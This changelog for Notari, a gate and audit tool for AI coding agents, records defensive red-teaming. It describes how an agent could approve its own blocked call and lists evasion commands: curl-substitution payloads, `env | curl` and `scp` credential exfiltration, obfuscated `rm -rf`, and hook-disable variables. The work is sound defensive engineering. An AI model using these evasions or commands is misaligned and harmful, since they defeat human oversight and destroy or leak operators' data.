**The product pivoted to Change Control, and this wave makes the repo honestly match it.** Notari's headline is now a CI/CD pull-request gate: `notari begin` captures the human-approved task and scope into `.notari/contract.json`, `notari verify` diffs `base..HEAD` against that contract (scope match, per-added-line secret scan, sensitive-surface classification, logged exceptions), composes a `PASS` / `NEEDS_REVIEW` / `BLOCK` verdict, and writes a tamper-evident **Change Passport** (`passport.json` + PR-ready `passport.md`) that cites the `verification.run` audit MAC. A composite GitHub Action (`action.yml`) runs it on every PR and publishes a commit Status Check. The pivot (98bf17b) removed the MCP proxy, the macOS Seatbelt/ESF sandbox, the desktop dashboard, and the out-of-band notification channels; the local PreToolUse gate, Touch ID approvals, and the HMAC audit chain remain as a clearly-scoped defense-in-depth surface. Verified end-to-end this wave: in-scope diff → PASS, out-of-scope diff → BLOCK with the path named, passport citing the chain.

**Why Change Control is the headline (and the local gate is not):** the CI gate runs in a process the agent cannot reach, so it is an *enforced* boundary that produces *provable* evidence; the local app-layer gate is real defense-in-depth but is bypassable by a determined adversary (write-then-run, flag reorder, inherited-env, ungated egress, `docs/SECURITY-MODEL.md` limits 1-4). The README, SECURITY.md, and SECURITY-MODEL.md now lead with the claim the code can back and scope the rest honestly; the claims-calibration table in SECURITY-MODEL.md is the launch gate for all copy.

**Fixed a broken `HEAD`.** The committed Claude Code adapter imported `notari.code_scan` and called `learning.record_decision_learning`, but both lived only in the uncommitted working tree, so a fresh checkout would `ImportError`/`AttributeError` on the write and hot paths. Landed both: `code_scan.py` is a deterministic AST scan of about-to-be-written Python for destructive shapes (`shutil.rmtree`, `os.system`, `exec(b64decode(...))`), a partial close of the write-then-run loophole (limit 3) at write time; `record_decision_learning` de-duplicates the three inlined learning folds on the hot paths (audit #46). Tests in `tests/test_code_scan.py`.

**`mypy --strict` is green and enforced.** Cleared the residual type errors (stale Touch ID import ignores routed through a mypy override, an `Any` return cast in the bash-allowlist cache, and a dead orphan-reap block left over from the daemon removal) and dropped the `|| true` on the CI mypy step, so the `typed-strict` badge, the `py.typed` marker, and the `Typing :: Typed` classifier are now claims the build actually enforces. `ruff` and `ruff format` were already clean and hard-gated.

**Numbers reconciled to ground truth + pinned.** Replaced the stale, self-contradictory headline counts (the README said 24,478 audit entries and "18 vs 26" secret patterns; LAUNCH said 11k entries / 598 tests) with durable phrasing tied to reality, 32k+ entries over ~45 days, 26 vendor secret patterns, 1030+ tests. `tests/test_doc_counts.py` pins the secret-pattern count as single-source-of-truth and fails if the README and `secrets._PATTERNS` ever disagree again (audit #5/#31/#44).

**Doc hygiene.** Removed `docs/HOOK-VS-PROXY.md` (it documented the deleted proxy). Untracked `docs/marketing/*` (kept on disk, gitignored): pre-pivot positioning and 12-standard compliance claims that overclaim for an alpha and describe removed surfaces. SECURITY.md now states supply-chain controls honestly (pip-audit blocking is real and enforced; Trusted Publishing / Scorecard / SBOM are marked planned, not present) and supported versions moved 0.1.x → 0.2.x. `FINISH-STATUS.md` records the full 58-finding triage and the identity decision with its rationale.

### Wave 10, approval-flow hardening + self-approval fix

**SECURITY, `notari approve` no longer lets an agent approve its own blocked call.** Dogfooding a real blocked force-push exposed a hole: when Touch ID is unavailable, `notari approve` used to fall through to a typed-token-only approval. But the agent's own process has no GUI/Secure-Enclave session, so `touchid.is_available()` is always False there - and the agent can read the raw token from `notari approvals list` - which meant an agent could read its own token and self-approve its own CRITICAL block with zero human involvement, defeating the entire "even you cannot walk past it until I approve" model. Fixed: an unavailable sensor now **refuses** approval by default (emitting `approve.biometric.deny`), so approval can only happen from a session where Touch ID actually fires (the operator's GUI Terminal). `--no-biometric` remains an explicit, logged opt-in for genuine headless use; `--require-biometric` overrides it (paranoid mode). Regression tests in `tests/test_approvals.py` verify the refusal and the opt-in.

**`notari approve --latest` (smoother human-in-the-loop).** The same dogfooding showed the token UX was fiddly: the operator had to copy an exact token string, and the audit log shows a *hashed* token id (the Tier-0 privacy fix) that resembles the token but isn't. `notari approve --latest` (and a bare `notari approve`) now resolves to the most recently issued pending block, so the operator just confirms "yes, the thing I was asked about" with Touch ID - no copying. Backed by `ApprovalStore.latest_pending()`, which skips already-approved and expired tokens even when newer.

### Wave 9, classifier false-positive sweep

The inverse of the Wave 8 bypass audit: where that closed false *negatives* (dangerous commands slipping through), this closes false *positives* (safe commands wrongly escalated to HIGH/CRITICAL). Over-blocking is itself a security failure - a gate that pauses on `git rm --cached` and `pip install` trains the operator to yes-spam, which is the exact failure mode the gate exists to prevent. A 30-agent sweep battery-tested 6,354 realistic safe commands across 30 domains (git, docker, kubectl, npm, pip/uv, cargo, go, the cloud CLIs, filesystem, text processing, db clients, and more) through the real classifier and surfaced 43 false positives across 9 over-firing patterns. Six were unambiguous classifier bugs and are fixed; each fix is paired with a regression test asserting the genuinely-dangerous twin still fires, so a narrowing never silently re-opens a bypass (`tests/test_false_positives_2026_06.py`).

**Fixed classifier bugs:** (a) `git rm --cached` / `git rm` read as a destructive shell `rm`, git rm is repo-scoped and recoverable, now excluded via a `(?<!git )` guard, and `git rm --cached` is explicitly LOW; (b) `npm publish --dry-run` (which uploads nothing, and is the policy's own recommended pre-flight) no longer matches the `npm publish` CRITICAL; (c) `.env.example` / `.env.sample` templates and docs whose name merely contains `.env` (`deploy.env.md`) no longer match the credential-read patterns, while real `.env` / `.env.local` still do; (d) `scp -i ~/.ssh/key file host:` no longer false-fires, the credential must be the source arg before the remote target, not an `-i`/`-F` auth-flag value (real `scp ~/.aws/credentials host:` exfil, including with an `-i` flag present, still CRITICAL); (e) `eval "$(direnv hook bash)"` / `eval $(ssh-agent -s)` shell-init idioms are no longer CRITICAL, `eval` of a command substitution is CRITICAL only when it fetches/decodes remote content (`eval "$(curl ...)"`).

**Posture decisions (operator-confirmed):** package installs (`pip`/`npm`/`brew install`) downgraded from HIGH to MEDIUM, the dominant noise source (27 of 43), and supply-chain risk from a malicious package is not something a command-name regex adjudicates well; `open <url>` downgraded HIGH→MEDIUM; `env` / `printenv` kept HIGH deliberately, because that classification marks the session's lethal-trifecta taint state and downgrading it would weaken a real exfil defense, not just remove a prompt.

### Wave 8, classifier bypass audit (Tier-0/1/2)

Three rounds of empirical red-teaming against `classify_command`, each running a battery of evasions through the real classifier and closing only the slips it confirmed, with the genuinely-unbounded shapes kept on the record as xfail residual tests rather than chased with fragile regex. Tests: 874 → 970. The threat model (`docs/SECURITY-MODEL.md`) is updated so limits 1 and 4 reflect what is now caught versus what remains residual.

**Tier-0 (2026-06-11 audit)** closed the literal-form bypasses: `cat '.env'` / `cat "$HOME/.aws/credentials"` reading LOW because quote-masking erased the credential path, `rm --recursive --force` (long flags) reading as a single-file rm, `env | curl` exfil being auto-allowable, approve-tokens being readable+replayable from the audit log (now only a sha256 prefix is logged), malformed-input fail-open (now fail-closed), and the live `NOTARI_SKIP_DISABLE_AUTH` bypass var (removed). 12 tests in `tests/test_audit_fixes_tier0.py`.

**Tier-1 (2026-06-12)** closed the cheap, well-known obfuscations a wider probe still found slipping as MEDIUM: `${IFS}`/`$IFS` whitespace games (now normalised to a space before classification), single-variable reconstruction (`x=rm; $x -rf`, caught via a backreference tying a destructive-verb assignment to its later dereference), `printf`/`echo` payloads piped to an interpreter, and `wget --post-file` credential exfil. 23 tests + 2 xfail residual (glob-expanded binary paths) in `tests/test_audit_fixes_tier1.py`.

**Tier-2 (2026-06-12)** closed a further 19 slips from a 35-shape probe: ANSI-C `$'\x72\x6d'` escape reconstruction (decoded before matching, the same principled approach as `${IFS}`), command-substitution binary resolution (`$(echo rm) -rf`), `eval` of a destructive literal, `shred`, and a real silent-allow bug where `git branch -D` matched the LOW `git branch` list pattern and was auto-allowed (plus `git reflog expire` / `git filter-branch`). Also a family of non-pipe credential-egress channels the `read | curl` pattern missed, `scp`/`curl -F @cred`/`curl --data-binary @cred`/`nc < cred`/`openssl < cred`, `find -name id_rsa`, interpreter one-liners that read a file/env and POST it, and env-var gate-disable (`export CLAUDE_HOOKS_DISABLED=1`). This is a partial mitigation for limit 4, not egress gating. 21 tests + 2 xfail residual (importance-unknown truncation, write-then-run loophole) in `tests/test_audit_fixes_tier2.py`. Verified zero new false-positives against a benign battery.

### Wave 7, one-command off switch + kill-test hardening

Shipped the operator-requested easy on/off switch and closed four real gate bypasses found while building the adversarial test suite. Tests: 840 → 874.

**`notari off` / `notari on`, a true, bounded, audited off switch** (`src/notari/pause.py`, aliases `notari pause` / `notari resume`). One command turns the gate fully off when it's in the way, instead of the trail-destroying escape hatches (hand-editing settings.json, or `--dangerously-skip-permissions`) that the kill-test doc warns push operators away from the gate entirely. The honesty contract that keeps it safe: (1) BOUNDED, every pause auto-expires (default 1h, hard max 24h), so a forgotten pause self-heals; (2) LOGGED, `gate.paused` / `gate.resumed` are their own audit events carrying reason + duration, and the resume bracket is closed even on auto-expiry; (3) MARKED, every tool call allowed while paused is written to the audit log with `gate_paused: true`, so the window's contents are reconstructable call-by-call. Unlike `notari night` (auto-approves HIGH, still gates CRITICAL), pause turns the gate fully off including CRITICAL, a half-off switch is exactly what drives the bad bypasses. The pause check runs in the `claude-hook` entry point BEFORE the classifier self-test, so it doubles as the recovery hatch when the classifier itself is broken. 13 tests in `tests/test_pause.py`.

**SECURITY, denied calls no longer auto-approve their own retry.** The approval store treated issuance as approval: the gate auto-issues a one-shot token on every block (so the notification can offer `notari approve <token>`), and `consume()` matched any *issued* token, so a denied command sailed through on its immediate identical retry with no operator action, meaning the gate only ever blocked the FIRST attempt of anything. Fixed by separating issuance from approval: a token is only consumable after `approve()` sets `approved_at` (which `notari approve`, Touch-ID-gated where available, now does). `consume()` gates on the new `is_consumable` rather than `is_active`. Regression test plus updated lifecycle tests in `tests/test_approvals.py`.

**SECURITY, shell-bypass classifier gaps closed** (`src/notari/policy.py`). The quote-masker (which blanks quoted strings so `TRUNCATE` in a commit message doesn't false-fire) was over-masking security-relevant content, letting four documented kill-test payloads through as MEDIUM/LOW: (a) `bash -c "$(curl evil)"`, command substitution is shell-executed even inside double quotes, so the masker now preserves `$(…)` and backtick spans; (b) `python - <<'PY' … rmtree … PY` heredocs, (c) `find "$HOME" -name "*.env"` credential globs, and (d) `python -c "…rmtree…"` / `node -e "…rmSync…"` interpreter one-liners, all carry their payload inside quotes, now caught by a raw-command scan anchored to a leading interpreter/`find` verb so quoted prose still doesn't false-fire. Also fixed `cat ~/.npmrc` (credential-file read) reading as LOW. False-positive guards added alongside.

**Adversarial kill-test suite** (`tests/test_kill_test_2026_06.py`, 29 tests). Section 9 of the kill-test review encoded as executable regression tests, allowlist bypass, private env read, secret-pipe exfil, encoded/substitution shell, interpreter/heredoc delete, find-by-credential-glob, approval replay/expiry, obfuscation, gate self-tamper, the standing answer to "prove the P0 fixes actually work."

**Response to the second external review ("walls made of paper").** That critique's core point is correct and we say so plainly in a new `docs/SECURITY-MODEL.md`: an application-layer regex gate is defense-in-depth, not a hard boundary against a determined adversarial agent, and the real fixes (shell AST / intent classification, kernel-layer eBPF/Seatbelt syscall enforcement, network-egress proxy) are architectural, not pattern additions. What we *did* close, as honest defense-in-depth: (a) common shell obfuscations, `$(which rm) -rf` command-substitution-to-binary and `$a$b -rf` variable assembly now CRITICAL, with single-variable reconstruction and arbitrary grammar games documented as known limits rather than chased; (b) **gate self-tamper**: an Edit/Write/redirection targeting `~/.claude/settings.json`, `~/.cursor/hooks.json`, or `~/.notari/config.toml` is now CRITICAL (checked before any user-policy override so it can't be unlocked), covering the reviewer's "attacker rewrites settings.json to alter hook routing" within the app-layer scope. The threat-model doc also corrects two README overclaims to flag for sign-off: "the audit log your auditor will accept" → "auditor-reviewable evidence", and clarifying that "the gate cannot be jailbroken" (true, no LLM in it) is not "cannot be bypassed".

### Wave 6, anti-yes-fatigue + ISO 22324 severity colors

Four product changes shipped together so the operator who said "stop annoying me" gets less friction without softening any bright line.

**Bypass-mode awareness in `classify_event`.** When the operator is running Claude Code with `--dangerously-skip-permissions` (or has set `NOTARI_BYPASS_MODE=1` / `CLAUDE_DANGEROUSLY_SKIP_PERMISSIONS=1`), Notari silently logs default-HIGH events instead of prompting. They show up in the audit log, in `notari saves`, and in `notari watch` exactly as before, just without the y/N round-trip the operator already opted out of. Critical class never softens (rm -rf, force-push, DROP TABLE, sudo, secret-detected, trifecta-closed all still gate). Detection precedence: hook-payload field (`permission_mode` / `bypass_mode` / `dangerously_skip_permissions`, forward-compatible against Anthropic exposing it) > env var > default off. 11 tests in `tests/test_bypass_mode.py`.

**Auto-promote frequently-approved patterns in-flow.** New detector `detect_auto_promote_candidate` fires the first time a pattern crosses 5 approvals within a 7-day window with 0 denies. Surfaces as a `policy.promotion_suggested` suggestion in `~/.notari/suggestions.jsonl` and as an inline hint under the next block message for the same pattern. Critical/secret/trifecta pattern IDs are excluded as defense in depth. Operator confirms with `notari suggestions promote`; nothing auto-applies. 7 tests in `tests/test_auto_promote.py`.

**Session-scoped approval memory (`src/notari/session_approvals.py`).** Within one Claude Code session, an exact (tool_name, args-digest) pair the operator already approved via one-shot token no longer re-asks. Storage: `~/.notari/session_approvals/<session_id>.json`, atomic tmp-rename writes at 0o600, 24h hard TTL per entry. Path-traversal-resistant session ID sanitization. Critical/secret/trifecta classes never qualify. Audit log still grows fully on the bypassed prompt - this only suppresses the operator-facing y/N. 10 tests in `tests/test_session_approvals.py`.

**ISO 22324 + NIST/CIS-aligned severity colors in `notari saves` / `notari insights` / `notari watch`** (`src/notari/severity.py`). Single source of truth for the color + icon + text-label mapping across CLI and browser surfaces. Critical = red + `X` icon, high/medium = yellow + `!` / `~`, ok / trust auto-allow = green + `+`, trifecta = red + `*`, chain = magenta + `=`, secret = red + `$`, pin-refusal = red + `X`. Every paint() output keeps the icon in plain mode so NO_COLOR terminals and screen readers still convey severity; color is decoration. `notari watch` palette retuned: medium moved from blue (#6a9bf4) to amber-soft (#e6a23c) so it matches ISO 22324's warning-yellow band; every risk row in the browser TUI now leads with the same single-char icon as the CLI. 12 tests in `tests/test_severity.py`.

Validation: ISO 22324:2015 (Societal security - Emergency management - Guidelines for colour-coded alerts), NIST SP 800-61 r2 § 3.2.6, CIS Critical Security Controls v8, OWASP risk-rating taxonomy all agree on red=critical, yellow=warning, green=safe. Accessibility primary source: no-color.org convention; icon-paired-with-color is the documented WCAG 1.4.1 mitigation for color-blind users.

Tests: 812 → 852. 40 new tests across the four files above. Lint clean on touched files. Zero regressions.

### Wave 5, rigid menu commands + integrate path + cross-user learning design

Strategic shift: the open-source Notari becomes a tool with an actively-useful surface (not just a "pause button" people forget about until something breaks). Three new top-level commands plus a privacy-respecting plan for collective learning.

**`notari saves`, rigorous, audit-log-grounded value report.** Streams the audit log line-by-line (safe on hundred-MB chains), filters to a configurable window (`--today` / `--week` / `--month` / `--all` / `--since YYYY-MM-DD`), and separates **verified counts** (every event type the log emits) from **estimated time saved** (with the per-prompt assumption documented inline). Reports: trust-scope auto-allows, critical-risk blocks, secrets caught, Touch ID approvals consumed/denied, tool-description rug-pulls refused, trifecta enforcements, scope violations, chain repairs, top-N patterns blocked (canonicalized from raw reason text via 18 normalizers anchored to `policy.py`), the first critical catch in the window. Time-saved estimate uses configurable bounds (2.5s to 5s per y/N prompt). Pure aggregation, no LLM. Implemented in `src/notari/saves.py` (~310 lines) + 42 tests covering every metric path against synthetic fixtures. Verified against the live 22k-event audit log: 61 critical blocks, 15 trifecta enforcements, 32 `rm -rf` catches across the window.

**`notari insights`, per-pattern analysis + recommendations.** Goes deeper than `saves`: for each pattern, computes fire frequency, block-vs-ask ratio, most-recent fire, and a calibrated heuristic recommendation (`keep critical` / `trust-path candidate` / `watching (low signal)` / `review (mixed signal)`). Surfaces trust-path effectiveness ranked by auto-allows-per-path. Flags sessions worth reviewing (trifecta closes, chain repairs, critical blocks between 2-4am as the "probable tired-eyes catches" heuristic). Output includes explicit downgrade candidates and per-row next-step CLI suggestions. Implemented in `src/notari/insights.py` (~280 lines) + 19 tests. Verified against the live log: Bash (default) correctly flagged as trust-path candidate (78 asks, 0 blocks); 5 trifecta sessions surfaced for review.

**`notari integrate <agent>`, teach your coding agent to query Notari data.** No LLM ships in Notari. Instead, this command appends a Notari-instructions snippet to the user's coding-agent rules file (`~/.claude/CLAUDE.md` for Claude Code, `./.cursorrules` for Cursor, `./CONVENTIONS.md` for Aider). The snippet lists the deterministic `notari` commands the agent can run when the user asks "what did the agent do this morning?" or "show me recent blocks." The user's existing coding agent does the inference; Notari provides the data layer. Auto-detects installed agents, idempotent via a `<!-- notari-integration v1 -->` marker, supports project-scope and per-user-global-scope installs, includes `--remove` for clean uninstall. Implemented in `src/notari/integrate.py` (~250 lines) + 18 tests covering install / idempotent re-run / refresh-on-drift / uninstall / content-preservation.

**`docs/research/cross-user-learning-design-2026-06.md`, privacy-respecting design exploration.** Three architecture paths laid out with honest tradeoffs: Path A (community policy packs, no telemetry, human-curated PRs), Path B (opt-in aggregated statistics with k-anonymity + differential privacy + no cross-day linkage), Path C (federated-style local-only learning that publishes signed pattern-deltas). Recommendation: ship Path A in v0.4, Path C in v0.5, Path B only if v0.6+ community demand warrants. The recommendation keeps no-telemetry-by-default as a hard default.

**Six new feature ideas captured as `[NEEDS RESEARCH]` tasks**, not built unattended:
- `notari audit export --format soc2-evidence-pack` (tar.gz with chain-verified slice + per-control summary + auditor PDF)
- `notari audit export --format eu-ai-act-article-12` (Article-12-shaped evidence with biometric retention semantics)
- Retention policy enforcement (`[retention]` config block with presets soc2-1y / eu-ai-act-6mo / eu-ai-act-biometric-24mo / hipaa-6y / glba-7y; verify each against primary regulator source before shipping)
- Multi-party approval for Article 14 dual-verification (2-of-N Touch ID / WebAuthn)
- Compliance mapping prose docs in `docs/compliance/`
- Vanta / Drata / Secureframe evidence-vault connectors (precondition: ship the SOC 2 evidence pack format first)

Each captured task includes the research questions that need answering before code lands.

Tests: 733 → 812. 79 new tests across `test_saves.py` (42), `test_insights.py` (19), `test_integrate.py` (18). Lint clean. Zero regressions.

### Wave 4, open-source-first reframe + prompt injection as a first-class feature

**Strategic reframe**: Loomiq landing page (paid consulting SKUs + Stripe Payment Links) moved from `web/loomiq-landing/` to `docs/marketing/future-loomiq-saas/` with a README explaining "deploy this after first 100 GitHub stars." The OSS launch wave runs first; charging on Day 1 splits the marketing message. Triggers documented for when to flip the paid surface on.

**README refresh** for emotional conversion:
- Disaster story (Replit Lemkin, Cursor rm -rf, GitHub PAT leak, Nov 2025 Anthropic Claude Code hijack) hoisted to the top.
- "Three reasons to install Notari in 30 seconds" up front: destructive-action refusal, prompt-injection defense, audit log your auditor will accept.
- Calibrated comparison table vs Microsoft AGT, AEGIS, Anthropic native PreToolUse, Cisco AI Defense / F5 CalypsoAI / Lasso / Pillar, Vanta / Drata / Secureframe, Lakera / NeMo / Prompt Security, Cerbos / Permit.io / OPA / WorkOS, Invariant Labs. Each row names the other tool's strengths before naming Notari's wedge.
- New top-level "Prompt injection defense, the layered story" section pulling the four-layer defense (no-LLM-in-gate, lethal trifecta enforcement, tool description pinning, secret detection) into one place. Pointer at the dedicated marketing doc.

**New `src/notari/prompt_injection.py` heuristic scanner**: 15 published-research-cited regex patterns across the standard taxonomy categories (direct instruction injection, role-token spoofing, context manipulation, instruction override, data exfiltration). Every pattern carries a `source=` attribution citing the academic paper or community guide it's drawn from (Liu et al. Open-Prompt-Injection benchmark, AWS Prescriptive Guidance, OpenAI ChatML format, Meta Llama INST format, Anthropic turn-marker convention, Willison Lethal Trifecta, Shen et al. USENIX DAN-jailbreak family, Maxim AI 2026 Defense Guide). Observation-only signal per OWASP LLM01:2025's explicit guidance that no regex set can guarantee mitigation; hits surface in the audit log + a new `notari scan-prompts` CLI for pre-ingestion review of third-party content (web fetches, RAG corpora, user-uploaded documents). 31 tests covering every pattern + published attack-template corpora; if any documented attack template stops matching, the pattern set has regressed.

**New marketing docs**:
- `docs/marketing/prompt-injection-defense.md`: dedicated page for developers shipping agents that scour the internet (research bots, RAG-driven retrieval, scrapers). Explains the four-layer defense, the 2025 academic consensus on why content-classifier-alone defenses are bypassed at >90%, and what Notari explicitly does NOT defend against (calibrated).
- `docs/marketing/why-notari-vs-others.md`: full honest comparison vs every named competitor in the agent-governance space. Each section names the other tool's strengths before Notari's wedge. Closes with the one-line positioning sentence and the wedge / weakness summary.
- `docs/marketing/future-loomiq-saas/README.md`: explanation of why the paid landing page is parked + the trigger conditions for flipping it on.

### Wave 3, marketing artifacts

- **EU AI Act August 2026 readiness guide** at `docs/marketing/eu-ai-act-august-2026-readiness.md`. Primary-source citations from `artificialintelligenceact.eu` for Articles 12 (record-keeping), 14 (human oversight), 19 (retention), and 26 (deployer obligations). Spells out the three gaps most current deployments have (no agent-tool-call logs, no tamper-evidence, weak human-oversight evidence) and maps Notari's audit-event taxonomy onto each Article's requirement. Closes with the four-week onboarding plan for getting compliant before August 2, plus the $4,500 Evidence Pack engagement CTA.
- **Coding-agent incident recovery guide** at `docs/marketing/coding-agent-incident-recovery.md`. SEO-targeted at the post-incident search queries ("claude code deleted my files", "cursor agent rm -rf", "ai agent committed secrets"). Lead with "first three things" (stop the agent, don't touch the disk, screenshot scrollback) then per-failure-mode recovery: `rm -rf`, force-push, `DROP TABLE`, leaked secrets, accidental prod deploy, fabrication-to-pass-tests. Each failure mode closes with the Notari prevention path.
- **README "Further reading" section** added before Security, pointing at all three marketing docs plus the existing `clients.md` and `byo-agent.md`. Discoverability for the v0.3-prep marketing assets.

### Wave 2, polish round

- **`notari onboard` trusted-directories prompt**: instead of silently adding `cwd` to `[trust]` paths, the wizard now asks `trust current directory ($cwd)?` with default Yes and offers a follow-up prompt to add additional paths. The "fix for approval-prompt fatigue" feature surfaces explicitly to new users.
- **CLI integration tests**: new `tests/test_cli_integration.py` (21 tests) exercises the new commands (`onboard`, `scan-secrets`, `audit export --pack`, `commit-hook-install`, `commit-hook-uninstall`, `git-hook` shim) via `typer.testing.CliRunner`. Caught a real bug in the `git-hook` Typer command (positional args from the prepare-commit-msg shim weren't being forwarded to `prepare_commit_msg`); fixed by switching the command to `context_settings={"allow_extra_args": True}` and reading from `ctx.args`. Without the integration tests, this would have shipped broken.
- **Line numbers in `SecretHit`**: `scan(text)` now computes the 1-indexed line where each hit starts, and `hit_summary(hits)` renders them as `GitHub Personal Access Token (classic) (line 42)` instead of just the pattern name. `notari scan-secrets` output now prints `path/to/file.py:42: GitHub PAT at line 42` in editor-jumpable format.
- **`notari scan-secrets` respects `.gitignore`**: when invoked inside a git repo, the scanner walks via `git ls-files --cached --others --exclude-standard` so `node_modules`, `.venv`, build artifacts, etc. are skipped without manual filtering. Falls back to `rglob` outside a repo or with `--no-gitignore`.
- **`commit-hook-install` bakes the absolute `notari` binary path** into the installed `prepare-commit-msg` script at install time (resolves `sys.executable`'s sibling `notari`, falls back to `shutil.which("notari")`, final fallback is the literal string `notari`). Before this fix, the hook silently no-op'd whenever the user's shell at commit time didn't have the install's venv activated.
- **`pdf` optional dependency**: new `pip install notari[pdf]` extra installs `weasyprint>=62` as a cross-platform PDF renderer for `notari audit export --pack`. The headless-browser path (Chrome / Brave / Edge / Chromium) is still tried first; weasyprint is the fallback when no system browser is available. Linux users without Chrome can now produce the evidence-pack PDF cleanly.
- **README "What's mature vs framework-prepared" section refreshed**: added rows for `notari onboard`, secret detection on file writes, `notari audit export --pack`, the prepare-commit-msg hook integration, and the per-tool hook-adapter v0.3 roadmap item for Cline / Aider / Continue / Windsurf / Zed (today via MCP-proxy mode only). Updated dogfood numbers from "10k+ entries" to "22k+ entries verified end-to-end".
- **AIUC-1 control-mapping one-pager** published at `docs/marketing/aiuc-1-mapping.md`. Rows: Notari audit event types. Columns: AIUC-1 controls in the Accountability, Reliability, and Security domains (E015 / E015.2 / D003.1 / D003.3 / D003.4 / C007.3 / REL-01 / SEC-01 / SEC-02 / SOC-01). Cells: which event satisfies which control with payload field references and ✓ direct vs ▲ partial coverage. The single canonical outreach artifact for Schellman / Armilla / Vouch.

### Added, `commit-hook-install` / `commit-hook-uninstall` + `notari git-hook`

- New `notari commit-hook-install` wires a `prepare-commit-msg` hook into a repo's `.git/hooks/`. The hook finds the most recent active agent session (configurable freshness window, default 4h) and appends a `#`-prefixed comment block to the commit message buffer carrying session id, time window, tool call / blocked / asks / Touch ID counts, top changed directory, TDR if not 1.0, and a capped list of block reasons + to-verify items. Git treats the lines as comments by default, so the block adds context without polluting the commit message unless the user uncomments specific lines. Skips merge / squash / amend commits where prepending is wrong. Idempotent (`# === Notari session summary ===` marker is the recognition string). Refuses to overwrite a non-Notari existing hook so we don't silently break someone's hook chain. Uninstall is symmetric. Implemented in `src/notari/githook.py` plus a `notari git-hook` shim that's invoked by the installed script. 18 new tests.

### Added, `notari audit export --pack` one-command compliance PDF

- `notari audit export` grew a `--pack` flag that enables every standard at once (EU AI Act Art 12 + 14 + 19, AIUC-1, NIST AI RMF, NIST GenAI Profile, ISO/IEC 42001, SOC 2 Common Criteria, MITRE ATLAS) and renders a real PDF via headless Chrome / Brave / Edge / Chromium (no LaTeX dependency required, no new Python deps). New `--nist`, `--iso-42001`, `--soc2`, `--mitre-atlas` flags allow per-standard selection. New `--format pdf` and `--format all` options. New `--open` flag opens the PDF in the OS default viewer (Preview on macOS, xdg-open on Linux). Verified end-to-end against the live audit log (22,143 events → 39 controls → intact chain → 483KB PDF in ~3s). This is the deliverable for the $4,500 EU AI Act Evidence Pack SKU.
- Helper functions `_render_html_to_pdf` and `_open_path` are local to `cli.py` to keep the public library surface clean.

### Added, `notari scan-secrets` and runtime secret-detection on file writes

- New `src/notari/secrets.py` ships 18 vendor-format credential patterns (AWS access keys, OpenAI legacy + project keys, Anthropic API keys, GitHub classic + fine-grained PATs + OAuth + App tokens, Stripe live + test + restricted keys, Slack bot + user tokens + webhook URLs, Google API keys, JWTs, PEM-encoded private keys, HuggingFace tokens). `scan(text)` returns `SecretHit` records that never persist the matched value (only pattern name + offset + length, so the scanner is safe to use on audit-logged content). `scan_args(tool_name, args)` is the integration helper for file-write tools (Edit / MultiEdit / Write / NotebookEdit; walks MultiEdit's `edits` list element-by-element).
- Wired into `notari.adapters.claude_code.classify_event` so any Edit / Write / NotebookEdit whose new content contains a secret is escalated to `Risk.CRITICAL` with reason `secret detected in write: <pattern_summary>` and the safer-alternative suggestion `move the value to a secrets manager / env var and reference it by name`. This is the direct mitigation for the GitHub PAT leak failure mode cited in every Notari pitch and in Anthropic's November 2025 incident class.
- New CLI command `notari scan-secrets <path>...` scans files or directories and exits non-zero on any hit. Useful as a pre-commit check or in CI.
- 27 new tests in `tests/test_secrets.py` covering each pattern + the adapter integration.

### Added, Plain-English session receipts

- `Receipt` gained four narrative fields (`blocks_summary`, `asks_summary`, `biometric_approvals`, `top_changed_dir`) populated by `derive_from_events` from existing event types (no new event types written). New `narrate(receipt)` function renders a Receipt as a deterministic plain-English paragraph: *"between 2026-06-08 09:14:22 and 11:42:11 the agent ran 12 tool calls, touched 2 files mostly in src/auth, refused 1 destructive operation, and confirmed 1 critical action via Touch ID. Trust delivery rate 92%. Blocked: Bash: rm -rf is critical-risk."* Deterministic template, no LLM, no probabilistic anything. Verified live against the audit log on three real sessions; reads naturally.
- `notari receipts show` now opens with the narrative paragraph and follows with the structured did / changed / uncertain / to_verify blocks below. New `--prose` flag suppresses the structured detail and prints only the paragraph (one-line shell-friendly output).
- 15 new tests in `tests/test_receipt_narrate.py`.

### Added, Compliance crosswalk: NIST AI RMF, ISO 42001 A.6.2.8, SOC 2, MITRE ATLAS

- The control mapping that drives `notari audit export` moved from a 612-line hardcoded `CONTROLS` tuple in `src/notari/exports.py` to a data file at `src/notari/controls.toml`. Adding new control mappings is now TOML editing, not Python editing.
- Added **NIST AI RMF** rows (GOVERN-1.4, MAP-4.1, MEASURE-2.7, MEASURE-2.8, MANAGE-4.1) and **NIST GenAI Profile** rows (GENAI-MG-3.1 for tool-call provenance, GENAI-MS-2.6 for pre-deployment testing).
- Added **ISO/IEC 42001:2023** rows: A.6.2.8 (the headline "AI System Recording of Event Logs" control whose required fields read like Notari's audit schema), plus A.6.2.6 (operation and monitoring) and A.6.2.7 (lifecycle documentation).
- Added **SOC 2 Common Criteria** rows: CC6.1 / CC6.2 / CC6.3 (logical access), CC7.2 / CC7.3 / CC7.4 (monitoring, evaluation, incident response), CC8.1 (change management for agent-initiated changes), CC9.1 / CC9.2 (risk mitigation + vendor risk). Each carries the honest caveat that the AICPA has not issued AI-specific TSC, so individual auditor acceptance is auditor-specific.
- Added **MITRE ATLAS** mitigation rows: Publish Poisoned AI Agent Tool (mitigated by `pinning.py`), Escape to Host (mitigated by the CVE-2025-59536 subcommand-chain bypass gate at `policy.py:333`), broad Tool Misuse class.
- Added five additional **AIUC-1** Accountability rows mapping to the published changelog: E015.2 (agent logging with intermediate steps + sub-agents), D003.1 (tool authorization), D003.3 (MCP call log), D003.4 (chained-operation approval), C007.3 (anti-automation-bias review).
- Split the old `ART-12-RETENTION` row into `ART-12-AUTO-LOGGING`, `ART-12-TAMPER-EVIDENT`, and `ART-19-RETENTION` to match the actual EU AI Act statute structure (Art 12 = automatic logging + tamper evidence; Art 19 = retention period).
- Total: 39 controls across 12 standard families, up from 10 controls across 4 families. `aggregate()`'s default `standards` list expanded to include all 9 family names so they all appear in the export by default.

### Added, `notari onboard` interactive first-run setup

